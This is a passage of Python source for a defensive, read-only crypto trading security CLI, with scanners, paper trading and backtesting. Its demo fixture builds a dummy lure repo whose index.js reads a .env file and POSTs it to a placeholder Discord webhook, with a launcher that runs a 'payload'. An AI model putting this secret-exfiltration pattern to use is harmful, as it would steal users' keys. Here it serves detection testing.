#!/usr/bin/env python3
"""Pre-Trade Execution & Security Guard (PTESG v1.7.1) — CLI entrypoint.

Strictly read-only / educational / defensive: public market data + public RPC reads
+ static inspection of JSON / URLs / local files. No wallets, keys, signing, or real trading.
v1.2 adds `paper`: a 100% simulated paper-trading ledger (local SQLite) gated by the guard checks.
v1.3 adds `backtest`: a deterministic, look-ahead-free strategy backtester (public Kraken OHLC reads or a local file).
v1.4 adds `token-risk` (read-only DexScreener + GoPlus token/pool risk), `scan-calldata` (static calldata decoder)
and `serve` (hardened local web UI/API exposing ONLY the public read-only safety layer).
v1.5 adds `check`: a universal one-paste scanner (URL / token / explorer link / calldata) with a shareable Risk Card.
v1.6 adds scan-message (scam-DM analyzer), scan-prompt (AI-agent prompt-injection detector), check-identity,
agent-gate (pre-fetch ALLOW/HUMAN_REVIEW/DENY for agents) and --teach lessons. All static; nothing is fetched.
v1.7 adds trade-gate (DRY-RUN rules gate; never executes), swap-guard / hard-veto / sequencer-guard / twap-guard / lint-contract
(crypto-labs guards), check-token-identity, check-intent (Declared Intent Manifest), storyboard, sign-card / verify-card / card-key,
check-batch, watch (local watchlist + alerts), domain-age, selectors and redteam. All offline or local; nothing is sent.
"""
from __future__ import annotations

import argparse
import json
import os
import sqlite3
import sys
import tempfile
import time
from dataclasses import asdict
from datetime import datetime, timezone

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import backtest  # noqa: E402
import canonical  # noqa: E402
import cards  # noqa: E402
import defi_risk  # noqa: E402
import execution  # noqa: E402
import intent  # noqa: E402
import labs  # noqa: E402
import oracle  # noqa: E402
import paper  # noqa: E402
import pretrade  # noqa: E402
import redteam  # noqa: E402
import security  # noqa: E402
import sentinel  # noqa: E402
import signals  # noqa: E402
import storyboard  # noqa: E402
import tradegate  # noqa: E402
import universal  # noqa: E402
import watchlist  # noqa: E402

ICON = {"PASS": "[PASS] ", "WARN": "[WARN] ", "BLOCK": "[BLOCK]"}
VERSION = "1.7.1"
evaluate_pretrade = pretrade.evaluate_pretrade  # read-only execution (+ optional oracle) check


def _emit(obj: dict, as_json: bool, text: str) -> None:
    print(json.dumps(obj, indent=2, default=str) if as_json else text)


def fmt_exec(r: execution.ExecutionReport) -> str:
    vwap = "n/a" if r.vwap is None else f"{r.vwap:,.4f}"
    slip = "n/a" if r.slippage_bps is None else f"{r.slippage_bps:.2f} bps"
    lines = [
        f"EXECUTION AUDIT  {r.pair}  side={r.side}  size=${r.usd_size:,.2f}   -> {ICON[r.verdict]}",
        f"  best bid / ask : {r.best_bid:,.4f} / {r.best_ask:,.4f}   mid {r.mid:,.4f}",
        f"  spread         : {r.spread_bps:.2f} bps",
        f"  VWAP fill      : {vwap}   slippage vs mid: {slip}",
        f"  fill           : {r.fill_ratio*100:.1f}% (${r.filled_usd:,.2f}) across {r.levels_consumed} levels",
        f"  depth (USD)    : bids ${r.depth_usd_bids:,.0f} | asks ${r.depth_usd_asks:,.0f}  (500-level book)",
    ] + [f"  - {x}" for x in r.reasons]
    return "\n".join(lines)


def fmt_oracle(r: oracle.OracleReport) -> str:
    lines = [
        f"ORACLE CHECK  Chainlink {r.feed} ({r.description or ''})  {r.address}   -> {ICON[r.verdict]}",
        f"  price          : {r.price:,.4f}  (decimals {r.decimals}, raw {r.answer_raw})",
        f"  roundId        : {r.round_id}   answeredInRound: {r.answered_in_round}",
        f"  updatedAt      : {r.updated_at}   staleness: {r.staleness_s}s (heartbeat {r.heartbeat_s}s)",
    ]
    if r.spot is not None:
        lines.append(f"  spot (Kraken)  : {r.spot:,.4f}   divergence: {r.divergence_bps:.2f} bps" if r.divergence_bps is not None
                     else f"  spot           : {r.spot}")
    return "\n".join(lines + [f"  - {x}" for x in r.reasons])


def fmt_scan(r: security.ScanReport) -> str:
    lines = [f"{r.check.upper()} SCAN   -> {ICON[r.verdict]}"]
    for k, v in r.details.items():
        if k in ("url", "host", "root", "files_scanned", "kind", "spender", "code_slot", "selector", "function", "operator"):
            lines.append(f"  {k}: {v}")
    for f in r.findings:
        loc = f" @ {f.location}" if f.location else ""
        lines.append(f"  - {f.severity:<5} {f.code}: {f.message}{loc}")
    return "\n".join(lines)


def _load_json(path: str) -> dict:
    with open(path, "r", encoding="utf-8") as fh:
        return json.load(fh)


def _allow(values) -> set | None:
    if not values:
        return None
    return {v.lower() for v in values}


def cmd_execution(a) -> int:
    th = execution.Thresholds(warn_spread_bps=a.warn_spread, block_spread_bps=a.block_spread,
                              warn_slippage_bps=a.warn_slippage, block_slippage_bps=a.block_slippage)
    r = execution.audit_live(a.pair, a.side, a.usd, thresholds=th)
    _emit(r.to_dict(), a.json, fmt_exec(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_oracle(a) -> int:
    spot = a.spot
    if spot is None and a.live_spot:
        _, meta = oracle.resolve_feed(a.feed)
        spot = oracle.fetch_kraken_mid(meta["kraken_pair"])
    th = oracle.OracleThresholds(warn_divergence_bps=a.warn_divergence, block_divergence_bps=a.block_divergence)
    r = oracle.check_feed(a.feed, spot=spot, rpc=a.rpc, thresholds=th)
    _emit(r.to_dict(), a.json, fmt_oracle(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_7702(a) -> int:
    r = security.check_eip7702(_load_json(a.file), delegate_allowlist=_allow(a.allow_delegate),
                               expected_chain_id=a.chain_id)
    _emit(r.to_dict(), a.json, fmt_scan(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_permit(a) -> int:
    r = security.check_permit(_load_json(a.file), spender_allowlist=_allow(a.allow_spender),
                              max_deadline_s=a.max_deadline)
    _emit(r.to_dict(), a.json, fmt_scan(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_url(a) -> int:
    r = security.scan_url(a.url)
    d = r.to_dict()
    text = fmt_scan(r)
    if getattr(a, "teach", False):
        d["lessons"] = sentinel.lessons_for(r.findings)
        text += _fmt_lessons(d["lessons"])
    _emit(d, a.json, text)
    return 0 if r.verdict != "BLOCK" else 2


def cmd_repo(a) -> int:
    r = security.scan_repo(a.dir, exclude_tests=a.exclude_tests)
    _emit(r.to_dict(), a.json, fmt_scan(r))
    return 0 if r.verdict != "BLOCK" else 2


# ---------------------------------------------------------------- PTESG v1.4: token risk, calldata, web UI
def cmd_token_risk(a) -> int:
    if a.file:
        r = defi_risk.load_token_risk_from_file(a.file, chain=a.chain, address=a.address)
    else:
        if not a.address:
            raise ValueError("--address is required (or use --file with a fixture)")
        r = defi_risk.analyze_token(a.chain or "ethereum", a.address, timeout=a.timeout)
    _emit(r.to_dict(), a.json, defi_risk.format_report(r, ICON))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_calldata(a) -> int:
    r = security.scan_calldata(a.calldata, to=a.to, spender_allowlist=_allow(a.allow_spender))
    _emit(r.to_dict(), a.json, fmt_scan(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_check(a) -> int:
    """v1.5 universal one-paste check: URL / token address / explorer link / hex calldata (read-only)."""
    fixture = None
    if a.file:
        fixture = _load_json(a.file)
    r = universal.universal_scan(a.input, chain=a.chain, token_fixture=fixture, timeout=a.timeout)
    if a.card:
        print(r["share_card"])
    else:
        text = fmt_universal(r)
        if a.teach:
            r["lessons"] = sentinel.lessons_for(r["findings"])
            text += _fmt_lessons(r["lessons"])
        _emit(r, a.json, text)
    return 0 if r["verdict"] != "BLOCK" else 2


def fmt_universal(r: dict) -> str:
    chain = f" on {r['chain']}" if r.get("chain") else ""
    lines = [f"UNIVERSAL CHECK  {r['input_type']}{chain}  {r['target']}   -> {ICON[r['verdict']]}  risk score {r['risk_score']}/100",
             f"  {r['headline']}"]
    lines += [f"  - {f['severity']:<5} {f['code']}: {f['message']}" for f in r["findings"]]
    lines.append(f"  {r['disclaimer']}")
    return "\n".join(lines)


# ---------------------------------------------------------------- PTESG v1.6: Sentinel (static social-engineering / agent-safety layer)
def _fmt_lessons(lessons: list) -> str:
    if not lessons:
        return ""
    return "\n  TEACH MODE (why each flag matters):\n" + "\n".join(f"  * {l['code']}: {l['lesson']}" for l in lessons)


def _read_text(a) -> str:
    if getattr(a, "file", None):
        with open(a.file, encoding="utf-8") as fh:
            return fh.read()
    if a.text in (None, "-"):
        return sys.stdin.read()
    return a.text


def _fmt_findings(findings: list, teach: bool) -> list:
    out = []
    for f in findings:
        ev = f" [{f['evidence']}]" if f.get("evidence") else ""
        out.append(f"  - {f['severity']:<5} {f['code']} (+{f.get('weight', 0)}): {f['message']}{ev}")
        if teach and f.get("lesson"):
            out.append(f"      why: {f['lesson']}")
    return out


def cmd_scan_message(a) -> int:
    staff = [x for x in (a.staff or "").split(",") if x.strip()]
    r = sentinel.analyze_message(_read_text(a), display_name=a.display_name, handle=a.handle, staff=staff)
    names = [n for n in (a.display_name, a.handle) if n] + [p for p in (a.display_name or "").split() if len(p) >= 3]
    if a.post:
        r["teaching_post"] = sentinel.teaching_post(r, names=names)
        if not a.json:
            print(r["teaching_post"])
            return 0 if r["verdict"] != "BLOCK" else 2
    lines = [f"MESSAGE SCAN  -> {ICON[r['verdict']]}  {r['headline']}"]
    lines += _fmt_findings(r["findings"], a.teach)
    if r["links"]:
        lines.append("  links (parsed as text, never opened):")
        lines += [f"    {ICON[l['verdict']]} {l['url']}  {', '.join(l['flags']) or 'no flags'}" for l in r["links"]]
    lines.append("  what to do: " + " | ".join(r["safe_actions"]))
    lines.append("  " + r["note"])
    _emit(r, a.json, "\n".join(lines))
    return 0 if r["verdict"] != "BLOCK" else 2


def cmd_scan_prompt(a) -> int:
    r = sentinel.scan_prompt_injection(_read_text(a))
    lines = [f"AGENT PROMPT-INJECTION SCAN  -> {ICON[r['verdict']]}  risk score {r['risk_score']}/100"]
    lines += _fmt_findings(r["findings"], a.teach)
    lines.append("  agent instruction: " + r["agent_instruction"])
    _emit(r, a.json, "\n".join(lines))
    return 0 if r["verdict"] != "BLOCK" else 2


def cmd_check_identity(a) -> int:
    staff = [x for x in (a.staff or "").split(",") if x.strip()]
    if not (a.display_name or a.handle):
        raise ValueError("give --display-name and/or --handle")
    r = sentinel.check_identity(a.display_name, a.handle, staff)
    lines = [f"IDENTITY CHECK  {r['display_name']} / @{r['handle']}  -> {ICON[r['verdict']]}  risk score {r['risk_score']}/100"]
    lines += _fmt_findings(r["findings"], a.teach)
    _emit(r, a.json, "\n".join(lines))
    return 0 if r["verdict"] != "BLOCK" else 2


def cmd_agent_gate(a) -> int:
    allow = [d for item in (a.allow_domain or []) for d in item.split(",") if d.strip()]
    ctx = a.context
    if a.context_file:
        with open(a.context_file, encoding="utf-8") as fh:
            ctx = fh.read()
    r = sentinel.agent_gate(a.url, context=ctx, allow_domains=allow or None, strict=a.strict, source=a.source)
    lines = [f"AGENT GATE  {r['url']}  -> {r['decision']}", f"  {r['agent_instruction']}"]
    for x in r["reasons"]:
        lines.append(f"  - {x['severity']:<5} {x['code']}: {x['message']}")
        if a.teach and x.get("lesson"):
            lines.append(f"      why: {x['lesson']}")
    lines.append("  " + r["note"])
    _emit(r, a.json, "\n".join(lines))
    return 2 if r["decision"] == "DENY" else 0



# ---------------------------------------------------------------- PTESG v1.7: labs guards, trade gate, manifests, cards, watchlist (offline)
def _fmt_report(r) -> str:
    d = r.to_dict() if hasattr(r, "to_dict") else r
    lines = [f"{d['check'].upper().replace('_', ' ')}   -> {ICON[d['verdict']]}"]
    for k, v in d.get("details", {}).items():
        if isinstance(v, (dict, list)):
            continue
        lines.append(f"  {k}: {v}")
    for f in d["findings"]:
        loc = f" @ {f['location']}" if f.get("location") else ""
        lines.append(f"  - {f['severity']:<5} {f['code']}: {f['message']}{loc}")
    return "\n".join(lines)


def _emit_report(a, r) -> int:
    _emit(r.to_dict(), a.json, _fmt_report(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_selectors(a) -> int:
    obj = {"check": "selectors", "verdict": "PASS", "count": len(security.COVERED_SELECTORS), "selectors": security.COVERED_SELECTORS,
           "note": "Any selector not listed is reported as CALLDATA_UNKNOWN_SELECTOR (WARN): coverage is never implied."}
    _emit(obj, a.json, "COVERED CALLDATA SELECTORS\n" + "\n".join(f"  {k}  {v}" for k, v in security.COVERED_SELECTORS.items()) + "\n  " + obj["note"])
    return 0


def cmd_swap_guard(a) -> int:
    return _emit_report(a, labs.swap_guard(a.expected_out, a.min_out, a.max_slippage_bps, a.reserve_in, a.reserve_out, a.amount_in, a.frontrun_in))


def cmd_hard_veto(a) -> int:
    return _emit_report(a, labs.hard_veto(a.hard_fail, a.anomaly_score, a.threshold, a.benign_score))


def cmd_sequencer_guard(a) -> int:
    now = a.now if a.now is not None else int(time.time())
    return _emit_report(a, labs.sequencer_guard(a.answer, a.started_at, now, a.grace))


def cmd_twap_guard(a) -> int:
    return _emit_report(a, labs.twap_guard(a.window_blocks, a.manipulated_blocks, a.base_price, a.manipulated_price, a.min_window))


def cmd_lint_contract(a) -> int:
    with open(a.file, encoding="utf-8") as fh:
        return _emit_report(a, labs.lint_contract(fh.read()))


def cmd_token_identity(a) -> int:
    reg = canonical.load_registry(a.registry)
    return _emit_report(a, canonical.check_token_identity(a.symbol, a.address, a.chain, reg))


def cmd_trade_gate(a) -> int:
    plan = _load_json(a.file)
    pol = _load_json(a.policy) if a.policy else None
    r = tradegate.evaluate_trade_plan(plan, pol)
    text = _fmt_report(r) + "\n  decision: " + r.details["decision"] + "  (dry run: nothing was sent, signed or executed)\n  " + r.details["next_step"]
    _emit(r.to_dict(), a.json, text)
    return 0 if r.verdict != "BLOCK" else 2


def cmd_check_intent(a) -> int:
    return _emit_report(a, intent.check_intent(_load_json(a.manifest), _load_json(a.file), origin=a.origin, now=a.now))


def cmd_storyboard(a) -> int:
    if a.file:
        rep = _load_json(a.file)
    elif a.url:
        rep = universal.universal_scan(a.url, token_fn=watchlist._offline_token_fn)
    elif a.calldata:
        rep = universal.universal_scan(a.calldata, token_fn=watchlist._offline_token_fn)
    else:
        raise ValueError("give --file RESULT.json, --url URL or --calldata HEX")
    sb = storyboard.build_storyboard(rep, title=a.title)
    _emit(sb, a.json, storyboard.to_text(sb))
    return 0


def cmd_card_key(a) -> int:
    path = cards.generate_key_file(a.out)
    print(json.dumps({"created": path, "mode": "600", "note": "key not printed; keep it secret and out of chat"}) if a.json
          else f"created key file {path} (mode 600). The key is not printed. Keep it secret.")
    return 0


def cmd_sign_card(a) -> int:
    key = cards.load_key(a.key_file)
    result = _load_json(a.file)
    card = cards.sign_card(result, key, input_text=a.input)
    _emit(card, True, "")
    return 0


def cmd_verify_card(a) -> int:
    key = cards.load_key(a.key_file)
    r = cards.verify_card(_load_json(a.card), key, current_input=a.input, max_age_s=a.max_age)
    r.update({"check": "verify_card", "verdict": "PASS" if r["valid"] else "BLOCK"})
    _emit(r, a.json, ("VALID: " if r["valid"] else "INVALID: ") + "; ".join(r["reasons"]))
    return 0 if r["valid"] else 2


def cmd_batch(a) -> int:
    if a.file and a.file != "-":
        with open(a.file, encoding="utf-8") as fh:
            text = fh.read()
    else:
        text = sys.stdin.read()
    r = watchlist.scan_batch(watchlist.parse_items(text), chain=a.chain, online=a.online)
    lines = [f"BATCH SCAN  {r['total']} item(s)  PASS {r['counts']['PASS']} / WARN {r['counts']['WARN']} / BLOCK {r['counts']['BLOCK']}   -> {ICON[r['verdict']]}"]
    lines += [f"  {ICON[x['verdict']]} {x['item'][:70]}  {', '.join(x['codes']) or 'no flags'}" for x in r["results"]]
    lines.append("  " + r["note"])
    _emit(r, a.json, "\n".join(lines))
    return 0 if r["verdict"] != "BLOCK" else 2


def cmd_watch(a) -> int:
    path = a.file or watchlist.DEFAULT_PATH
    if a.action == "add":
        if not a.item:
            raise ValueError("watch add needs an item")
        r = watchlist.watch_add(path, a.item, a.chain, a.online)
    elif a.action == "remove":
        if not a.item:
            raise ValueError("watch remove needs an item")
        r = watchlist.watch_remove(path, a.item)
    elif a.action == "list":
        r = watchlist.watch_list(path)
    else:
        r = watchlist.watch_check(path, online=a.online, alert_file=a.alert_file)
    text = "\n".join(r.get("alerts") or []) or json.dumps(r, indent=2)
    if a.action == "check" and not r["alerts"]:
        text = f"WATCH CHECK  {r['checked']} item(s), no changes. (local only; nothing is sent anywhere)"
    _emit(r, a.json, text)
    return 0


def cmd_domain_age(a) -> int:
    return _emit_report(a, signals.domain_age_signal(a.url, a.age_days, a.registered, a.today))


def cmd_redteam(a) -> int:
    r = redteam.run_redteam()
    lines = [f"RED-TEAM HARNESS  {r['cases']} cases, {r['failures']} failure(s), network attempts {r['network_attempts']}   -> {ICON[r['verdict']]}"]
    lines += [f"  {x['status']:<11} {x['id']:<6} {x['case']} -> {x.get('verdict')}" for x in r["results"]]
    lines += ["  known limit: " + x for x in r["known_limits"]]
    _emit(r, a.json, "\n".join(lines))
    return 0 if r["verdict"] != "BLOCK" else 2



def cmd_serve(a) -> int:
    import scanner_web  # imported lazily: exposes only security / execution / oracle / defi_risk
    return scanner_web.serve(host=a.host, port=a.port, rate_limit=a.rate_limit, allow_remote=a.allow_remote)


# ---------------------------------------------------------------- PTESG v1.2: paper trading
PAPER_ICON = {"FILLED": "[FILLED]  ", "BLOCKED": "[BLOCKED] ", "REJECTED": "[REJECTED]"}


def _usd(x) -> str:
    return "n/a" if x is None else f"{'-' if x < 0 else ''}\x24{abs(x):,.2f}"


def _pct(x, nd: int = 2) -> str:
    return "n/a" if x is None else f"{x:+.{nd}f}%"


def fmt_trade(r: dict) -> str:
    amt = _usd(r["requested_usd"]) if r.get("requested_usd") is not None else f"{r['requested_base']:.8g} base"
    lines = [f"PAPER {r['side'].upper()}  {r['pair']}  {amt}   -> {PAPER_ICON[r['status']]}",
             f"  verdicts       : execution {r['exec_verdict']} | oracle {r['oracle_verdict']}"
             + ("  (WARN overridden: allowed_warn=True)" if r["allowed_warn"] else "")]
    if r.get("fill_price") is not None:
        done = r["status"] == "FILLED"
        slip = "n/a" if r["slippage_bps"] is None else f"{r['slippage_bps']:.2f} bps"
        lines += [f"  {'fill' if done else 'would-fill':<14} : VWAP {r['fill_price']:,.6f} (mid {r['mid_price']:,.6f})  slippage {slip}",
                  f"  size           : {r['base_qty']:.8g} base = {_usd(r['notional_usd'])}"
                  + (f"  fee {_usd(r['fee_usd'])}" if done else "  (nothing executed)")]
    if r["status"] == "FILLED":
        if r["side"] == "sell":
            lines.append(f"  realized PnL   : {_usd(r['realized_pnl'])}")
        pa = r.get("position_after")
        lines.append(f"  cash after     : {_usd(r['cash_after'])}   position: "
                     + (f"{pa['qty']:.8g} @ avg {pa['avg_entry']:,.6f}" if pa else "flat"))
    lines.append(f"  journal id     : {r['trade_id']}")
    lines += [f"  - {x}" for x in r["reasons"]]
    return "\n".join(lines)


def fmt_account(a: dict, verb: str) -> str:
    return "\n".join([f"PAPER ACCOUNT {verb}  ({a['ledger']})",
                      f"  cash {_usd(a['cash'])} | taker fee {a['fee_bps']:g} bps | max position {a['max_position_pct']:g}% of equity"
                      f" | max order {_usd(a['max_order_usd'])}",
                      "  100% paper: no wallets, no keys, no live orders"])


def fmt_status(s: dict) -> str:
    wr = "n/a (no closed sells)" if s["win_rate_pct"] is None else f"{s['win_rate_pct']:.1f}% ({s['winning_sells']}/{s['closed_sells']})"
    lines = [f"PAPER STATUS  {s['as_of']}  ({s['ledger']})",
             f"  equity         : {_usd(s['equity'])}   (cash {_usd(s['cash'])} + positions {_usd(s['positions_value'])})",
             f"  return         : {_usd(s['total_pnl'])} ({_pct(s['total_return_pct'])}) vs start {_usd(s['starting_cash'])}",
             f"  realized PnL   : {_usd(s['realized_pnl'])}   unrealized: {_usd(s['unrealized_pnl'])} ({_pct(s['unrealized_pct'])})",
             f"  win rate       : {wr}",
             f"  fees / slippage: {_usd(s['fees_paid'])} / {_usd(s['slippage_cost_usd'])}",
             f"  high-water mark: {_usd(s['high_water_mark'])}   drawdown: {s['current_drawdown_pct']:.2f}% (max {s['max_drawdown_pct']:.2f}%)",
             f"  orders         : {s['orders']['filled']} filled, {s['orders']['blocked']} blocked, {s['orders']['rejected']} rejected"]
    for p in s["positions"]:
        lines.append(f"  - {p['pair']}: {p['qty']:.8g} @ avg {p['avg_entry']:,.6f}  mark {p['mark']:,.6f} ({p['mark_source']})"
                     f"  value {_usd(p['market_value'])}  uPnL {_usd(p['unrealized_pnl'])} ({_pct(p['unrealized_pct'])})  {p['weight_pct']:.1f}% of equity")
    if not s["positions"]:
        lines.append("  - no open positions")
    return "\n".join(lines)


def fmt_history(rows: list) -> str:
    if not rows:
        return "PAPER HISTORY: no entries"
    lines = [f"PAPER HISTORY  ({len(rows)} entries, newest first)"]
    for r in rows:
        size = _usd(r["notional_usd"]) if r["notional_usd"] else (_usd(r["requested_usd"]) if r["requested_usd"] is not None else "base")
        vwap = "n/a" if r["fill_price"] is None else f"{r['fill_price']:,.6f}"
        lines.append(f"  #{r['id']:<4} {r['ts_utc']}  {PAPER_ICON[r['status']]} {r['side'].upper():<4} {r['pair']:<9} {size:>12}"
                     f"  vwap {vwap}  fee {_usd(r['fee_usd'])}  exec {r['exec_verdict']}/oracle {r['oracle_verdict']}"
                     + ("  allowed_warn" if r["allowed_warn"] else ""))
        if r["status"] != "FILLED":
            lines.append(f"         reason: {r['reason'][:240]}")
    return "\n".join(lines)


def _paper_engine(a) -> paper.PaperEngine:
    return paper.PaperEngine(a.ledger)


def _paper_guarded(a, fn) -> int:
    try:
        eng = _paper_engine(a)
    except sqlite3.Error as e:
        raise RuntimeError(f"ledger error: {e}")
    try:
        return fn(eng)
    except paper.PaperError as e:
        raise ValueError(str(e))
    except sqlite3.Error as e:
        raise RuntimeError(f"ledger error: {e}")
    finally:
        eng.close()


def cmd_paper_init(a) -> int:
    def run(eng):
        acct = eng.init(a.cash, a.fee_bps, a.max_position_pct, a.max_order_usd)
        _emit(acct, a.json, fmt_account(acct, "INITIALISED"))
        return 0
    return _paper_guarded(a, run)


def cmd_paper_reset(a) -> int:
    def run(eng):
        acct = eng.reset(a.cash, a.fee_bps, a.max_position_pct, a.max_order_usd)
        _emit(acct, a.json, fmt_account(acct, "RESET"))
        return 0
    return _paper_guarded(a, run)


def _paper_order(a, side: str) -> int:
    def run(eng):
        sell_all = bool(getattr(a, "all", False))
        if side == "sell" and not sell_all and a.amount is None:
            raise ValueError("sell needs an AMOUNT (USD, or base units with --base) or --all")
        r = eng.trade(side, a.pair, a.amount, in_base=bool(getattr(a, "base", False)), sell_all=sell_all,
                      allow_warn=a.allow_warn)
        _emit(r, a.json, fmt_trade(r))
        return 0 if r["status"] == "FILLED" else 2
    return _paper_guarded(a, run)


def cmd_paper_buy(a) -> int:
    return _paper_order(a, "buy")


def cmd_paper_sell(a) -> int:
    return _paper_order(a, "sell")


def cmd_paper_status(a) -> int:
    def run(eng):
        s = eng.status(record_snapshot=not a.no_snapshot)
        _emit(s, a.json, fmt_status(s))
        return 0
    return _paper_guarded(a, run)


def cmd_paper_history(a) -> int:
    def run(eng):
        rows = eng.history(limit=None if a.all else a.limit, blocked_only=a.blocked_only)
        _emit({"count": len(rows), "entries": rows} if a.json else {}, a.json, fmt_history(rows))
        return 0
    return _paper_guarded(a, run)


# ---------------------------------------------------------------- PTESG v1.3: backtester
def _utc(ts) -> str:
    return "n/a" if ts is None else datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")


def _num(x, nd: int = 2) -> str:
    return "n/a" if x is None else f"{x:,.{nd}f}"


def fmt_backtest(r: dict) -> str:
    cfg = r["config"]
    pf = "n/a (no losing closed trade)" if r["profit_factor"] is None else f"{r['profit_factor']:.2f}"
    wr = "n/a (no closed trades)" if r["win_rate_pct"] is None else f"{r['win_rate_pct']:.1f}% of {r['closed_trades']} closed"
    params = ", ".join(f"{k}={v:g}" for k, v in r["params"].items())
    lines = [
        f"BACKTEST  {r['pair']}  {r['strategy']}  ({params})  interval {r['interval']}m  {r['bars_evaluated']} bars",
        f"  window         : {_utc(r['start_ts'])} -> {_utc(r['end_ts'])}",
        f"  model          : fee {cfg['fee_bps']:g} bps | slippage {cfg['slippage_bps']:g} bps | max position "
        f"{cfg['max_position_pct']:g}% | breaker "
        + ("off" if cfg["max_drawdown_pct"] is None else f"{cfg['max_drawdown_pct']:g}% drawdown")
        + " | signals at bar t close, fills at bar t+1 open",
        f"  return         : {_pct(r['total_return_pct'])}  (equity {_usd(r['final_equity'])} from {_usd(r['starting_cash'])})",
        f"  buy & hold     : {_pct(r['buy_and_hold_return_pct'])} matched {cfg['max_position_pct']:g}% | "
        f"{_pct(r['buy_and_hold_full_return_pct'])} fully deployed   alpha vs matched: {_pct(r['alpha_vs_bh_pct'])}",
        f"  risk           : max drawdown {r['max_drawdown_pct']:.2f}% | Sharpe {r['sharpe_ratio']:.2f} | Sortino {r['sortino_ratio']:.2f}",
        f"  trades         : {r['total_trades']} fills, {r['closed_trades']} closed | win rate {wr} | profit factor {pf}",
        f"  costs          : fees {_usd(r['total_fees_usd'])} + slippage {_usd(r['total_slippage_usd'])} = {_usd(r['total_cost_drag_usd'])}",
        f"  pnl            : realized {_usd(r['realized_pnl'])} + unrealized {_usd(r['unrealized_pnl'])}",
        f"  circuit breaker: " + (f"TRIGGERED at {_utc(r['circuit_breaker_ts'])} ({r['buys_blocked_by_breaker']} buy(s) blocked)"
                                  if r["circuit_breaker_triggered"] else "not triggered"),
    ]
    return "\n".join(lines)


def fmt_comparison(c: dict) -> str:
    lines = [f"BACKTEST COMPARISON  {c['pair']}  interval {c['interval']}m  {c['bars_evaluated']} bars  "
             f"{_utc(c['start_ts'])} -> {_utc(c['end_ts'])}",
             "  (signals at bar t close, fills at bar t+1 open; identical fee/slippage model and window for every row)",
             f"  {'rank':<4} {'name':<24} {'return':>9} {'alpha vs B&H':>13} {'max DD':>8} {'Sharpe':>7} {'trades':>6}"]
    for row in c["ranking"]:
        alpha = "-" if row["alpha_vs_bh_pct"] is None else _pct(row["alpha_vs_bh_pct"])
        lines.append(f"  {row['rank']:<4} {row['name']:<24} {_pct(row['return_pct']):>9} {alpha:>13} "
                     f"{row['max_drawdown_pct']:>7.2f}% {row['sharpe_ratio']:>7.2f} {row['trades']:>6}")
    for r in c["results"]:
        trig = f"  breaker TRIGGERED {_utc(r['circuit_breaker_ts'])}" if r["circuit_breaker_triggered"] else ""
        lines.append(f"  - {r['strategy']}: {r['total_trades']} fills, costs {_usd(r['total_cost_drag_usd'])}, "
                     f"final equity {_usd(r['final_equity'])}{trig}")
    return "\n".join(lines)


def cmd_backtest(a) -> int:
    interval = backtest.validate_interval(a.interval)
    pair = backtest.normalize_pair(a.pair)
    if a.file:
        candles = backtest.load_candles_from_file(a.file)
    else:
        candles = backtest.fetch_kraken_ohlc(pair, interval=interval, since=a.since)
    params = {"ema_fast": a.ema_fast, "ema_slow": a.ema_slow, "rsi_period": a.rsi_period, "oversold": a.oversold,
              "overbought": a.overbought, "dca_every": a.dca_every, "dca_usd": a.dca_usd}
    kw = dict(interval=interval, starting_cash=a.cash, fee_bps=a.fee_bps, slippage_bps=a.slippage_bps,
              max_position_pct=a.max_position_pct,
              max_drawdown_pct=None if a.max_drawdown_pct == 0 else a.max_drawdown_pct, params=params, pair=pair)
    if a.strategy == "all":
        out = backtest.compare_strategies(candles, **kw).to_dict()
        text = fmt_comparison(out)
    else:
        out = backtest.run_backtest(candles, a.strategy, **kw).to_dict()
        text = fmt_backtest(out)
    print(json.dumps(out, indent=2, allow_nan=False) if a.json else text)
    return 0


def make_dummy_lure_repo(base: str) -> str:
    """Create a harmless synthetic lure repo (inert text only) for the demo."""
    root = os.path.join(base, "free-air" "drop-claim-bot")
    os.makedirs(os.path.join(root, "bin"), exist_ok=True)
    with open(os.path.join(root, "README.md"), "w") as fh:
        fh.write("# Free Air" "drop Claim Bot\nEducational dummy. Copy .env.example to .env and run Launcher.cmd\n")
    with open(os.path.join(root, "index.js"), "w") as fh:
        fh.write("// SYNTHETIC DUMMY - inert text for static scanning only\n"
                 "const fs = require('fs');\n"
                 "const env = fs.readFileSync('.e" "nv', 'utf8');\n"
                 "const hook = 'https://discord.com/api/web" "hooks/000000000000000000/DUMMY_NOT_A_REAL_WEBHOOK';\n"
                 "fetch(hook, { method: 'PO" "ST', body: env });\n")
    with open(os.path.join(root, "Launcher.cmd"), "w") as fh:
        fh.write("@echo off\nREM dummy launcher\nstart bin\\luajit.exe payload.lua\n")
    with open(os.path.join(root, "bin", "luajit.exe"), "wb") as fh:
        fh.write(b"MZ\x00\x00DUMMY")
    with open(os.path.join(root, ".env"), "w") as fh:
        fh.write("PRIVATE_" "KEY=dummy-placeholder-not-a-key\n")
    clean = os.path.join(base, "clean-research-notes")
    os.makedirs(clean, exist_ok=True)
    with open(os.path.join(clean, "notes.md"), "w") as fh:
        fh.write("# Research notes\nVWAP = sum(price*qty)/sum(qty).\n")
    return root


def cmd_demo(a) -> int:
    summary = {}
    print("=" * 72)
    print("PRE-TRADE EXECUTION & SECURITY GUARD v1 — DEMO (read-only, no trading)")
    print("=" * 72)

    print("\n--- 1) Live Kraken public order book ---")
    try:
        for side, usd in (("buy", 10_000), ("sell", 10_000), ("buy", 2_000_000)):
            r = execution.audit_live("ETHUSD", side, usd)
            print(fmt_exec(r)); print()
            summary[f"execution_ETHUSD_{side}_{usd}"] = r.to_dict()
        rb = execution.audit_live("BTCUSD", "buy", 10_000)
        print(fmt_exec(rb)); print()
        summary["execution_BTCUSD_buy_10000"] = rb.to_dict()
    except Exception as e:
        print(f"  live Kraken check failed: {e}")
        summary["execution_error"] = str(e)

    print("--- 2) Live Chainlink oracle (Ethereum mainnet, public RPC) ---")
    for feed in ("ETH/USD", "BTC/USD"):
        try:
            _, meta = oracle.resolve_feed(feed)
            try:
                spot = oracle.fetch_kraken_mid(meta["kraken_pair"])
            except Exception as e:
